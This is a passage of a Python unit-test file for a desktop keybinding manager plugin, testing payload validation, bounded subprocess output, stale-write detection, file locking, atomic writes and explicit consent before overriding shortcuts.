            with self.subTest(text[:20]):
                with mock.patch.object(sys, "stdin", io.StringIO(text)):
                    payload, error = keybinds_manager._read_payload()
                self.assertIsNone(payload)
                self.assertIn(expected, error)

    def test_read_payload_refuses_a_terminal_instead_of_blocking(self):
        class FakeTTY(io.StringIO):
            def isatty(self):
                return True

        with mock.patch.object(sys, "stdin", FakeTTY("")):
            payload, error = keybinds_manager._read_payload()
        self.assertIsNone(payload)
        self.assertIn("no payload on stdin", error)

    def test_read_payload_caps_bytes_not_characters(self):
        # One multi-byte character per 4 bytes must hit the BYTE cap.
        text = "\u00e9" * keybinds_manager.MAX_PAYLOAD_BYTES
        with mock.patch.object(sys, "stdin", io.StringIO(text + "\n")):
            payload, error = keybinds_manager._read_payload()
        self.assertIsNone(payload)
        self.assertIn("cap", error)

    def test_read_payload_uses_the_real_binary_buffer(self):
        # The panel and CLI hand us a real stdin with .buffer; the StringIO
        # fallback above must not be the only exercised path.
        stream = io.TextIOWrapper(io.BytesIO(b'{"key": "A"}\n'),
                                  encoding="utf-8")
        with mock.patch.object(sys, "stdin", stream):
            payload, error = keybinds_manager._read_payload()
        self.assertEqual(error, "")
        self.assertEqual(payload, {"key": "A"})

    def test_a_closed_stdin_is_refused_with_json(self):
        with mock.patch.object(sys, "stdin", None):
            payload, error = keybinds_manager._read_payload()
        self.assertIsNone(payload)
        self.assertIn("no payload", error)

    def test_deeply_nested_json_is_refused_without_a_traceback(self):
        with mock.patch.object(sys, "stdin", io.StringIO("[" * 120000 + "\n")):
            payload, error = keybinds_manager._read_payload()
        self.assertIsNone(payload)
        self.assertIn("not valid JSON", error)

    def test_read_payload_accepts_one_json_object(self):
        with mock.patch.object(sys, "stdin", io.StringIO('{"key": "A"}\n')):
            payload, error = keybinds_manager._read_payload()
        self.assertEqual(error, "")
        self.assertEqual(payload, {"key": "A"})

    def test_payload_fields_are_type_and_length_checked(self):
        with self.assertRaises(ValueError):
            keybinds_manager._payload_text({"key": 5}, "key", 64)
        with self.assertRaises(ValueError):
            keybinds_manager._payload_text(
                {"command": "x" * 3000}, "command", keybinds_manager.MAX_CMD_LEN)
        with self.assertRaises(ValueError):
            keybinds_manager._payload_text({}, "command", 64, required=True)
        self.assertEqual(
            keybinds_manager._payload_text({"command": ""}, "command", 64,
                                           required=True), "")
        self.assertTrue(keybinds_manager._payload_flag({"keep_disabled": "1"},
                                                       "keep_disabled"))
        self.assertFalse(keybinds_manager._payload_flag({}, "keep_disabled"))
        with self.assertRaises(ValueError):
            keybinds_manager._payload_flag({"keep_disabled": 1}, "keep_disabled")

    def test_a_set_payload_that_forgot_its_command_is_refused(self):
        # The old argc guard rejected this; without a required-presence check the
        # backend blanked an existing row's command and reported success.
        payload = {"key": "SUPER + F13", "description": "d"}
        code, out = self._call_main(["keybinds_manager.py", "set"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 1, out)
        self.assertFalse(json.loads(out)["success"], out)
        self.assertIn("command is required", json.loads(out)["error"])
        self.assertEqual(self.path.read_text(), "")

    def test_unknown_payload_fields_are_refused(self):
        payload = {"key": "SUPER + F13", "command": "true",
                   "keepDisabled": True}
        code, out = self._call_main(["keybinds_manager.py", "set"],
                                    json.dumps(payload) + "\n")
        self.assertEqual(code, 1, out)
        self.assertFalse(json.loads(out)["success"], out)
        self.assertIn("keepDisabled", json.loads(out)["error"])

    def test_no_write_path_reads_binding_content_from_argv(self):
        source = (pathlib.Path(__file__).parent.parent / "backend"
                  / "keybinds_manager.py").read_text(encoding="utf-8")
        # Catches sys.argv[2], sys.argv[2:], and any other positional read.
        self.assertNotIn("sys.argv[2", source)
        self.assertNotIn("sys.argv[3", source)

    # -- bounded child output ---------------------------------------------

    def test_small_output_is_returned(self):
        rc, out, err = keybinds_manager._run_in_own_group(
            [sys.executable, "-c", "print('ok')"], 10)
        self.assertEqual(rc, 0)
        self.assertEqual(out.strip(), "ok")
        self.assertEqual(err, "")

    def test_stderr_is_captured_inside_the_same_budget(self):
        rc, out, err = keybinds_manager._run_in_own_group(
            [sys.executable, "-c",
             "import sys; sys.stderr.write('lua: bad thing')"], 10)
        self.assertEqual(rc, 0)
        self.assertEqual(out, "")
        self.assertIn("bad thing", err)

    def test_stdout_flood_is_killed_at_the_cap(self):
        started = time.monotonic()
        with self.assertRaises(keybinds_manager.OutputTooLarge):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c",
                 "import sys; sys.stdout.write('x' * 500000)"], 10,
                max_output=4096)
        self.assertLess(time.monotonic() - started, 10)

    def test_stderr_shares_the_same_budget(self):
        with self.assertRaises(keybinds_manager.OutputTooLarge):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c",
                 "import sys; sys.stderr.write('y' * 500000)"], 10,
                max_output=4096)

    def test_the_budget_is_shared_not_per_stream(self):
        # 3000 bytes on each stream is under 4096 apiece but over the shared cap.
        code = ("import sys; sys.stdout.write('x' * 3000); "
                "sys.stdout.flush(); sys.stderr.write('y' * 3000)")
        with self.assertRaises(keybinds_manager.OutputTooLarge):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c", code], 10, max_output=4096)

    def test_a_flooding_child_is_killed_and_reaped(self):
        pid_file = self.tmp / "flood.pid"
        code = ("import os, sys, time\n"
                "open(sys.argv[1], 'w').write(str(os.getpid()))\n"
                "while True: sys.stdout.write('x' * 4096); sys.stdout.flush()\n")
        with self.assertRaises(keybinds_manager.OutputTooLarge):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c", code, str(pid_file)], 10,
                max_output=4096)
        pid = int(pid_file.read_text())
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except ProcessLookupError:
                break
            time.sleep(0.05)
        else:
            self.fail(f"flooding child {pid} survived the group kill")

    def test_the_cli_wrapper_refuses_argv_without_running_the_backend(self):
        wrapper = (pathlib.Path(__file__).parent.parent
                   / "bin" / "omarchy-keybinds")
        r = subprocess.run([str(wrapper), "set", "SUPER + F13",
                            "SECRET_IN_ARGV"], capture_output=True, text=True,
                           env={"HOME": str(self.tmp), "PATH": os.environ["PATH"]})
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        self.assertIn("stdin", r.stderr)
        self.assertFalse(self.path.exists() and self.path.read_text())

    def test_a_grandchild_that_keeps_the_pipe_open_cannot_extend_the_call(self):
        # The direct child exits; the grandchild inherits stdout/stderr, so a
        # collector that waited for EOF would hang. The deadline must win.
        pid_file = self.tmp / "holder.pid"
        code = (
            "import subprocess, sys, time\n"
            "g = subprocess.Popen([sys.executable, '-c',\n"
            "    'import time; time.sleep(30)'])\n"
            "open(sys.argv[1], 'w').write(str(g.pid))\n"
            "time.sleep(0.1)\n"
        )
        started = time.monotonic()
        with self.assertRaises(subprocess.TimeoutExpired):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c", code, str(pid_file)], 1)
        self.assertLess(time.monotonic() - started, 10)
        pid = int(pid_file.read_text())
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except ProcessLookupError:
                break
            time.sleep(0.05)
        else:
            self.fail(f"grandchild {pid} survived the group kill")

    def test_timeout_kills_the_whole_group_not_just_the_child(self):
        pid_file = self.tmp / "grandchild.pid"
        code = (
            "import subprocess, sys, time\n"
            "child = subprocess.Popen([sys.executable, '-c',\n"
            "    'import time; time.sleep(30)'])\n"
            "open(sys.argv[1], 'w').write(str(child.pid))\n"
            "time.sleep(30)\n"
        )
        started = time.monotonic()
        with self.assertRaises(subprocess.TimeoutExpired):
            keybinds_manager._run_in_own_group(
                [sys.executable, "-c", code, str(pid_file)], 1)
        self.assertLess(time.monotonic() - started, 10)
        pid = int(pid_file.read_text())
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline:
            try:
                os.kill(pid, 0)
            except ProcessLookupError:
                break
            time.sleep(0.05)
        else:
            self.fail(f"grandchild {pid} survived the group kill")

    def test_reload_maps_output_overflow_to_failure(self):
        with mock.patch.object(keybinds_manager, "_hyprctl",
                               return_value="/usr/bin/hyprctl"), \
                mock.patch.object(keybinds_manager, "_run_in_own_group",
                                  side_effect=keybinds_manager.OutputTooLarge("x")):
            res = keybinds_manager.reload_hyprland()
        self.assertFalse(res["success"])
        self.assertIn("more configuration errors", res["config_errors"])

    def test_an_unreapable_compiler_refuses_instead_of_passing(self):
        # A compiler we could start but not reap produced no verdict. That used
        # to read as "" (a pass), letting an unchecked file be committed.
        with mock.patch.object(keybinds_manager, "_trusted_binary",
                               return_value="/usr/bin/luac"), \
                mock.patch.object(keybinds_manager, "_run_in_own_group",
                                  return_value=(None, "", "")):
            with self.assertRaises(keybinds_manager._CompileUnavailable):
                keybinds_manager._lua_compile_error("o.bind('A', 'b', 'c')")

    # -- QML side ----------------------------------------------------------

    def test_panel_writes_over_stdin_and_has_an_independent_watchdog(self):
        qml = (pathlib.Path(__file__).parent.parent
               / "KeybindsPanel.qml").read_text(encoding="utf-8")
        backend = ("Quickshell.env(\"HOME\") + \"/.config/omarchy/plugins/"
                   "meviusisback.keybinds/backend/keybinds_manager.py\"")
        for verb in ("set", "override", "reset", "enable", "disable"):
            with self.subTest(verb):
                # The verb is the ONLY argv element: no binding text can follow.
                self.assertIn(f"{backend}, \"{verb}\"]", qml)
        # Five binding verbs (set plus the dedicated override consent verb)
        # plus the two launcher-menu verbs carry a compare-and-swap stamp on stdin.
        self.assertEqual(qml.count("stdinEnabled: true"), 7)
        self.assertEqual(qml.count("onStarted: {"), 7)
        self.assertEqual(qml.count("JSON.stringify({"), 5)
        # The watchdog must actually be ARMED by every start path, and a stopped
        # write must reload once instead of double-reporting through its collector.
        self.assertIn("root.scheduleWatchdog()", qml)
        self.assertIn("if (stoppedWriter) {", qml)
        self.assertIn("root.handleWriteResult(text, \"Keybinding saved", qml)
        # One timer, independent of every Process signal, that stops workers.
        self.assertIn("id: workerWatchdog", qml)
        self.assertIn("repeat: false", qml)
        self.assertIn("writers.indexOf(w)", qml)
        self.assertIn("watchdogStopped = true", qml)


class TestHancoreSnapshotAndConsent(unittest.TestCase):
    """Marketplace HANCORE findings (#16526): stale writes and implicit
    shortcut overrides. These are the named tests the guard-deletion sweep runs."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self._saved_home = os.environ.get("HOME")
        os.environ["HOME"] = self._tmp.name
        os.makedirs(os.path.join(self._tmp.name, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self._tmp.name, ".config", "hypr", "bindings.lua")
        self._saved_path = keybinds_manager.USER_BINDINGS_PATH
        self._saved_defaults = keybinds_manager.parse_default_bindings
        self._saved_reload = keybinds_manager.reload_hyprland
        self._saved_menu = keybinds_manager.MENU_CONFIG_PATH
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.parse_default_bindings = lambda: []
        keybinds_manager.reload_hyprland = lambda: {
            "success": True, "reload_output": "", "config_errors": ""}

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved_path
        keybinds_manager.parse_default_bindings = self._saved_defaults
        keybinds_manager.reload_hyprland = self._saved_reload
        keybinds_manager.MENU_CONFIG_PATH = self._saved_menu
        if self._saved_home is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved_home
        self._tmp.cleanup()

    def _write(self, content):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write(content)

    def _read(self):
        with open(self.path, "r", encoding="utf-8") as f:
            return f.read()

    def _read_bytes(self):
        with open(self.path, "rb") as f:
            return f.read()

    # -- (a) compare-and-swap ----------------------------------------------

    def test_external_change_after_load_is_rejected_as_stale(self):
        self._write('o.bind("SUPER + A", "A", "a")\n')
        stamp = keybinds_manager.compute_file_stamp(self.path)
        # Another application writes a newer snapshot after the editor loaded.
        self._write('o.bind("SUPER + A", "A", "a")\n'
                    'o.bind("SUPER + B", "Other app", "b")\n')
        before = self._read_bytes()

        res = keybinds_manager.set_keybinding(
            "SUPER + C", "Mine", "mine", expected_stamp=stamp)
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        # The proposed edit is preserved in the answer, and the file was not
        # touched (including the external writer's newer row).
        self.assertEqual(res["proposed"]["command"], "mine")
        self.assertEqual(res["proposed"]["key"], "SUPER + C")
        self.assertEqual(self._read_bytes(), before)
        self.assertIn("Other app", self._read())

        # A retry with the fresh stamp succeeds and keeps the external row.
        fresh = keybinds_manager.compute_file_stamp(self.path)
        self.assertEqual(fresh["sha256"], res["stamp"]["sha256"])
        res2 = keybinds_manager.set_keybinding(
            "SUPER + C", "Mine", "mine", expected_stamp=fresh)
        self.assertTrue(res2["success"], res2)
        content = self._read()
        self.assertIn("Other app", content)
        self.assertIn('"Mine", "mine"', content)

    def test_final_cas_rejects_a_write_that_arrives_during_compilation(self):
        # The entry check is seconds old by the time luac and the .bak run. An
        # external editor saving in that window must win; the stale snapshot is
        # refused at the final check, immediately before the commit.
        self._write('o.bind("SUPER + A", "A", "a")\n')
        stamp = keybinds_manager.compute_file_stamp(self.path)
        external = ('o.bind("SUPER + A", "A", "a")\n'
                    'o.bind("SUPER + B", "External", "b")\n')

        def mutate_during_compile(*_args, **_kwargs):
            with open(self.path, "w", encoding="utf-8") as f:
                f.write(external)

        with mock.patch.object(keybinds_manager, "_assert_lua_compiles",
                               side_effect=mutate_during_compile):
            res = keybinds_manager.set_keybinding(
                "SUPER + C", "Mine", "mine", expected_stamp=stamp)
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        self.assertEqual(self._read(), external)
        self.assertNotIn("Mine", self._read())

    def test_forged_or_non_dict_stamp_is_rejected(self):
        self._write('o.bind("SUPER + A", "A", "a")\n')
        before = self._read()
        for bad in ("forged", 1, [], {"exists": True, "size": "x"}):
            with self.subTest(stamp=bad):
                res = keybinds_manager.set_keybinding(
                    "SUPER + C", "Mine", "mine", expected_stamp=bad)
                self.assertFalse(res["success"], res)
                self.assertTrue(res["stale"], res)
                self.assertEqual(self._read(), before)
        with self.assertRaises(ValueError):
            keybinds_manager._payload_stamp({"expected_stamp": "forged"})

    def test_model_carries_the_snapshot_stamp(self):
        self._write('o.bind("SUPER + A", "A", "a")\n')
        model = keybinds_manager.build_complete_model()
        self.assertIn("bindings_stamp", model)
        self.assertEqual(model["bindings_stamp"]["sha256"],
                         keybinds_manager.compute_file_stamp(self.path)["sha256"])

    def test_sourced_file_with_bindings_requires_override(self):
        # bindings.lua alone is not the whole config: a required/sourced file
        # that registers keys makes conflict detection incomplete. Fail closed.
        config_dir = os.path.dirname(self.path)
        extra = os.path.join(config_dir, "extra.lua")
        with open(extra, "w", encoding="utf-8") as f:
            f.write('o.bind("SUPER + K", "External", "external-cmd")\n')
        with open(os.path.join(config_dir, "hyprland.lua"), "w",
                  encoding="utf-8") as f:
            f.write('require("hypr.bindings")\nrequire("hypr.extra")\n')
        self._write("")

        model = keybinds_manager.build_complete_model()
        self.assertTrue(model["detection_limited"])
        self.assertIn(os.path.realpath(extra), model["unscanned_binding_sources"])

        res = keybinds_manager.set_keybinding("SUPER + K", "Mine", "mine")
        self.assertFalse(res["success"], res)
        self.assertTrue(res["detection_limited"], res)
        self.assertIn("limited", res["warning"].lower())
        self.assertEqual(self._read(), "")   # nothing written
        res2 = keybinds_manager.set_keybinding(
            "SUPER + K", "Mine", "mine", confirm_override=True)
        self.assertTrue(res2["success"], res2)

    def test_concurrent_writes_are_serialised_by_the_lock(self):
        self._write("")
        writers = 8
        barrier = threading.Barrier(writers)
        failures = []

        def add(i):
            try:
                barrier.wait(timeout=10)
                keybinds_manager.write_user_bindings(
                    lines_to_add=[{
                        "key": f"SUPER + F{i}",
                        "description": f"Mine {i}",
                        "command": f"cmd-{i}",
                    }],
                    unbinds_to_add=[f"SUPER + F{i}"])
            except BaseException as exc:  # noqa: BLE001 — surfaced below
                failures.append(exc)

        # Widen the read->write window: without the lock every thread reads the
        # same snapshot and the last commit wins (a lost update).
        with mock.patch.object(keybinds_manager, "_assert_lua_compiles",
                               side_effect=lambda *a, **k: time.sleep(0.02)):
            threads = [threading.Thread(target=add, args=(i,))
                       for i in range(writers)]
            for t in threads:
                t.start()
            for t in threads:
                t.join(20)

        self.assertEqual(failures, [])
        text = self._read()
        for i in range(writers):
            self.assertIn(f'cmd-{i}', text, f"lost concurrent write {i}:\n{text}")

    def test_atomic_write_never_exposes_a_partial_file(self):
        old = 'o.bind("SUPER + A", "A", "a")\n'
        self._write(old)
        real_replace = os.replace

        def slow_replace(src, dst):
            if os.path.abspath(os.fspath(dst)) == os.path.abspath(self.path):
                time.sleep(0.25)
            return real_replace(src, dst)

        new_binding = "x" * 400  # long enough that a partial write is obvious
        with mock.patch.object(keybinds_manager.os, "replace",
                               side_effect=slow_replace):
            t = threading.Thread(target=lambda: keybinds_manager.write_user_bindings(
                lines_to_add=[{"key": "SUPER + Z", "description": "Mine",
                               "command": new_binding}],
                unbinds_to_add=["SUPER + Z"]))
            t.start()
            samples = []
            deadline = time.time() + 0.15
            while time.time() < deadline and t.is_alive():
                samples.append(self._read_bytes())
                time.sleep(0.004)
            t.join(10)
            self.assertFalse(t.is_alive(), "writer did not finish")

        final = self._read_bytes()
        self.assertIn(b"Mine", final)          # the save really landed
        self.assertNotEqual(final, old.encode("utf-8"))
        self.assertTrue(samples)
        allowed = {old.encode("utf-8"), final}
        bad = [s for s in samples if s not in allowed]
        self.assertEqual(bad, [], "a reader saw a partially written bindings.lua")

    def test_menu_install_rejects_a_stale_stamp(self):
        menu_dir = os.path.join(self._tmp.name, ".config", "omarchy", "extensions")
        os.makedirs(menu_dir, exist_ok=True)
        menu_path = os.path.join(menu_dir, "omarchy-menu.jsonc")
        keybinds_manager.MENU_CONFIG_PATH = menu_path
        with open(menu_path, "w", encoding="utf-8") as f:
            f.write('{"other.site": {"label": "Site"}}\n')

        checked = keybinds_manager.check_menu_entry()
        self.assertTrue(checked["success"], checked)
        stamp = checked["stamp"]

        # Another application edits the launcher menu after the panel read it.
        with open(menu_path, "w", encoding="utf-8") as f:
            f.write('{"other.site": {"label": "Changed elsewhere"}}\n')
        with open(menu_path, "rb") as f:
            before = f.read()

        res = keybinds_manager.install_menu_entry(expected_stamp=stamp)
        self.assertFalse(res["success"], res)
        self.assertTrue(res["stale"], res)
        self.assertEqual(res["proposed"]["action"], "install")
        with open(menu_path, "rb") as f:
            self.assertEqual(f.read(), before)

        fresh = keybinds_manager.check_menu_entry()["stamp"]
        res2 = keybinds_manager.install_menu_entry(expected_stamp=fresh)
        self.assertTrue(res2["success"], res2)
        with open(menu_path, "r", encoding="utf-8") as f:
            self.assertIn(keybinds_manager.MENU_ENTRY_KEY, f.read())

    # -- (b) explicit override consent -------------------------------------

    def test_occupied_shortcut_needs_explicit_consent(self):
        self._write('o.bind("SUPER + K", "Close", "a")\n')
        before = self._read()

        res = keybinds_manager.set_keybinding("SUPER + K", "Mine", "mine", "", "")
        self.assertFalse(res["success"], res)
        self.assertTrue(res["occupied"], res)
        self.assertEqual(res["existing"][0]["description"], "Close")
        self.assertEqual(res["proposed"]["command"], "mine")
        self.assertEqual(self._read(), before)   # the binding is still there

        # The dialog's explicit confirm replaces it.
        res2 = keybinds_manager.set_keybinding(
            "SUPER + K", "Mine", "mine", "", "", confirm_override=True)
        self.assertTrue(res2["success"], res2)
        content = self._read()
        self.assertNotIn('"Close"', content)
        self.assertIn('"Mine", "mine"', content)
        # The success payload records what consent actually removed.
        self.assertEqual(res2["overridden"][0]["description"], "Close")

    def test_generic_set_payload_has_no_consent_field(self):
        set_keys = keybinds_manager.PAYLOAD_KEYS["set"]
        self.assertNotIn("confirm_override", set_keys)
        self.assertNotIn("force", set_keys)
        self.assertNotIn("override_conflicts", set_keys)
        self.assertIn("override", keybinds_manager.PAYLOAD_KEYS)
        self.assertEqual(set_keys, keybinds_manager.PAYLOAD_KEYS["override"])

    def test_shipped_default_also_needs_consent(self):
        keybinds_manager.parse_default_bindings = lambda: [
            {"key": "SUPER + K", "description": "Shipped", "action": "o.shipped()"}]
        self._write("")
        res = keybinds_manager.set_keybinding("SUPER + K", "Mine", "mine")
        self.assertFalse(res["success"], res)
        self.assertTrue(res["occupied"], res)
        self.assertEqual(res["existing"][0]["source"], "default")
        self.assertEqual(self._read(), "")
        res2 = keybinds_manager.set_keybinding(
            "SUPER + K", "Mine", "mine", confirm_override=True)
        self.assertTrue(res2["success"], res2)

    def test_writer_lock_never_lands_in_the_dotfiles_tree(self):
        # A dotfile-managed bindings.lua (config link -> dotfiles repo) must not
        # gain a permanent, git-visible lock sidecar from a save.
        runtime = os.path.join(self._tmp.name, "runtime")
        os.makedirs(runtime, exist_ok=True)
        dot_dir = os.path.join(self._tmp.name, "dotfiles", "hypr")
        os.makedirs(dot_dir, exist_ok=True)
        target = os.path.join(dot_dir, "bindings.lua")
        with open(target, "w", encoding="utf-8") as f:
            f.write("-- tracked in dotfiles\n")
        link_dir = os.path.join(self._tmp.name, ".config", "hypr")
        os.makedirs(link_dir, exist_ok=True)
        link = os.path.join(link_dir, "bindings.lua")
        if os.path.lexists(link):
            os.remove(link)
        os.symlink(target, link)

        saved_path = keybinds_manager.USER_BINDINGS_PATH
        saved_runtime = os.environ.get("XDG_RUNTIME_DIR")
        keybinds_manager.USER_BINDINGS_PATH = link
        os.environ["XDG_RUNTIME_DIR"] = runtime
        try:
            res = keybinds_manager.write_user_bindings(
                lines_to_add=[{"key": "SUPER + Z", "description": "Z",
                               "command": "z"}],
                unbinds_to_add=["SUPER + Z"])
            self.assertFalse(isinstance(res, dict) and res.get("stale"), res)
            with open(target, encoding="utf-8") as f:
                self.assertIn("z", f.read())
            # Neither the dotfiles target's directory nor the config link's
            # directory may contain the lock sidecar.
            self.assertEqual([n for n in os.listdir(dot_dir) if "lock" in n], [])
            self.assertEqual([n for n in os.listdir(link_dir) if "lock" in n], [])
            lock_dir = os.path.join(runtime, "meviusisback.keybinds")
            self.assertTrue(os.path.isdir(lock_dir), lock_dir)
            self.assertEqual(len(os.listdir(lock_dir)), 1, os.listdir(lock_dir))
        finally:
            keybinds_manager.USER_BINDINGS_PATH = saved_path
            if saved_runtime is None:
                os.environ.pop("XDG_RUNTIME_DIR", None)
            else:
                os.environ["XDG_RUNTIME_DIR"] = saved_runtime

    def test_replaced_lock_inode_is_refused(self):
        lock_path = os.path.join(self._tmp.name, "held.lock")
        fd = os.open(lock_path, os.O_CREAT | os.O_RDWR, 0o600)
        try:
            token = keybinds_manager._WriterLock(
                fd, lock_path, os.fstat(fd))
            token.verify()  # untouched path: still ours
            os.unlink(lock_path)
            with open(lock_path, "w", encoding="utf-8") as f:
                f.write("other")
            with self.assertRaises(ValueError):
                token.verify()
        finally:
            os.close(fd)

    def test_stamp_is_honest_for_an_oversized_file(self):
        padded = "-- " + ("a" * (keybinds_manager.MAX_FILE_BYTES + 50))
        self._write(padded)
        stamp = keybinds_manager.compute_file_stamp(self.path)
        self.assertTrue(stamp["truncated"], stamp)
        self.assertEqual(stamp["size"], os.path.getsize(self.path))
        # A normal file is not flagged as truncated.
        self._write("-- small\n")
        self.assertFalse(keybinds_manager.compute_file_stamp(self.path)["truncated"])

    def test_legacy_override_conflicts_flag_is_gone(self):
        # The finding named this flag; it must not be possible to re-open the
        # implicit override by passing it again.
        import inspect
        params = inspect.signature(keybinds_manager.set_keybinding).parameters
        self.assertNotIn("override_conflicts", params)

    def test_dialog_sends_consent_only_after_confirmation(self):
        root = pathlib.Path(__file__).parent.parent
        dialog = (root / "EditKeybindDialog.qml").read_text(encoding="utf-8")
        panel = (root / "KeybindsPanel.qml").read_text(encoding="utf-8")
        # A conflict opens a confirmation; only its onConfirmed handler sends
        # true. If a future edit made the plain Save send true, the ordering
        # and count assertions fail.
        self.assertIn("needsOverrideConsent", dialog)
        self.assertIn("overrideConfirmDialog.opened = true", dialog)
        self.assertEqual(dialog.count("root.submitBinding(true)"), 1, dialog)
        self.assertEqual(dialog.count("root.submitBinding(false)"), 1, dialog)
        confirm_at = dialog.index("onConfirmed:")
        self.assertLess(dialog.index("root.submitBinding(false)"), confirm_at)
        self.assertLess(confirm_at, dialog.index("root.submitBinding(true)"))
        self.assertIn('confirmText: "Override"', dialog)
        # The panel's plain save and its save-time conflict resend both use the
        # dedicated `override` verb, not a flag in the generic set payload.
        self.assertNotIn("confirm_override", panel)
        self.assertIn("overrideConflict === true ? overrideProc : setProc", panel)
        self.assertIn("root.startWorker(overrideProc", panel)
        self.assertIn("overrideConflictDialog.opened = true", panel)


class TestHancoreRoundTwo(unittest.TestCase):
    """Marketplace HANCORE round two (#17175): no unchecked write/reload, an
    explicit recovery that rolls back, conflict re-arm on stamp refresh, and a
    backup preserved by a refused final check."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self._saved_home = os.environ.get("HOME")
        os.environ["HOME"] = self._tmp.name
        os.makedirs(os.path.join(self._tmp.name, ".config", "hypr"), exist_ok=True)
        self.path = os.path.join(self._tmp.name, ".config", "hypr", "bindings.lua")
        self.backup = self.path + ".bak"
        self._saved = {
            "UBP": keybinds_manager.USER_BINDINGS_PATH,
            "defaults": keybinds_manager.parse_default_bindings,
            "reload": keybinds_manager.reload_hyprland,
        }
        keybinds_manager.USER_BINDINGS_PATH = self.path
        keybinds_manager.parse_default_bindings = lambda: []
        self.reload_calls = []
        keybinds_manager.reload_hyprland = lambda: (
            self.reload_calls.append(True) or
            {"success": True, "reload_output": "", "config_errors": ""})

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved["UBP"]
        keybinds_manager.parse_default_bindings = self._saved["defaults"]
        keybinds_manager.reload_hyprland = self._saved["reload"]
        if self._saved_home is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = self._saved_home
        self._tmp.cleanup()

    def _write(self, path, content):
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)

    def _read(self, path):
        with open(path, "r", encoding="utf-8") as f:
            return f.read()

    # -- (a) the compile check is mandatory, including on reload -----------

    def test_no_trusted_luac_refuses_the_save_and_never_reloads(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        self._write(self.path, original)
        saved_lookup = keybinds_manager._trusted_binary

        def _no_luac(name):
            if name in keybinds_manager.LUAC_NAMES:
                return ""
            return saved_lookup(name)

        keybinds_manager._trusted_binary = _no_luac
        try:
            # The check itself must say "unavailable", not silently return "".
            with self.assertRaises(keybinds_manager._CompileUnavailable):
                keybinds_manager._lua_compile_error('o.bind("SUPER + B", "B", "b")')
            res = keybinds_manager.set_keybinding(
                "SUPER + B", "B", "b")
        finally:
            keybinds_manager._trusted_binary = saved_lookup
        self.assertFalse(res["success"], res)
        self.assertIn("compiler", res["error"].lower())
        self.assertEqual(self._read(self.path), original)
        self.assertEqual(self.reload_calls, [], "a refused save must not reload")
        self.assertFalse(os.path.exists(self.backup),
                         "a refused save must not create or displace a backup")

    def test_reload_refuses_when_the_compile_check_cannot_run(self):
        self._write(self.path, 'o.bind("SUPER + A", "A", "a")\n')
        saved_lookup = keybinds_manager._trusted_binary

        def _no_luac(name):
            if name in keybinds_manager.LUAC_NAMES:
                return ""
            return saved_lookup(name)

        keybinds_manager._trusted_binary = _no_luac
        try:
            with mock.patch.object(keybinds_manager, "_hyprctl",
                                   return_value="/usr/bin/hyprctl"), \
                    mock.patch.object(keybinds_manager, "_run_in_own_group",
                                      side_effect=AssertionError("reload ran")):
                # setUp stubs the reload for the write verbs; use the real one.
                res = self._saved["reload"]()
        finally:
            keybinds_manager._trusted_binary = saved_lookup
        self.assertFalse(res["success"], res)
        self.assertIn("compiler", res["config_errors"].lower())
        self.assertEqual(self._read(self.path),
                         'o.bind("SUPER + A", "A", "a")\n')

    def test_an_unreapable_compiler_refuses_the_write(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        self._write(self.path, original)
        with mock.patch.object(keybinds_manager, "_trusted_binary",
                               return_value="/usr/bin/luac"), \
                mock.patch.object(keybinds_manager, "_run_in_own_group",
                                  return_value=(None, "", "")):
            res = keybinds_manager.set_keybinding("SUPER + B", "B", "b")
        self.assertFalse(res["success"], res)
        self.assertIn("compile check could not run", res["error"])
        self.assertEqual(self._read(self.path), original)
        self.assertEqual(self.reload_calls, [])

    # -- (a) explicit recovery with rollback ------------------------------

    def test_recovery_success_uses_the_backup_and_leaves_it_intact(self):
        self._write(self.path, 'o.bind("SUPER + A", "A", "a")\n')
        self._write(self.backup, 'o.bind("SUPER + OLD", "Old", "old")\n')
        before = os.stat(self.backup)
        res = keybinds_manager.recover_from_backup(
            expected_stamp=keybinds_manager.compute_file_stamp(self.path))
        self.assertTrue(res["success"], res)
        self.assertEqual(self._read(self.path),
                         'o.bind("SUPER + OLD", "Old", "old")\n')
        self.assertEqual(self._read(self.backup),
                         'o.bind("SUPER + OLD", "Old", "old")\n')
        after = os.stat(self.backup)
        self.assertEqual((before.st_ino, before.st_mtime_ns),
                         (after.st_ino, after.st_mtime_ns))
        self.assertEqual(len(self.reload_calls), 1)

    def test_a_failed_recovery_rolls_back_and_keeps_the_previous_backup(self):
        original = 'o.bind("SUPER + A", "A", "a")\n'
        backup = 'o.bind("SUPER + OLD", "Old", "old")\n'
        self._write(self.path, original)
        self._write(self.backup, backup)
        real_atomic = keybinds_manager._atomic_write_bindings_file
        calls = {"n": 0}

        def _fails_without_touching(path, content, target_dir, exists, **kwargs):
            calls["n"] += 1
            if calls["n"] == 1:
                # The atomic writer failed before it replaced anything. The
                # rollback still runs (under the CAS) and restores these bytes.
                raise OSError("simulated write failure")
            return real_atomic(path, content, target_dir, exists, **kwargs)

        with mock.patch.object(keybinds_manager, "_atomic_write_bindings_file",
                               side_effect=_fails_without_touching):
            res = keybinds_manager.recover_from_backup(
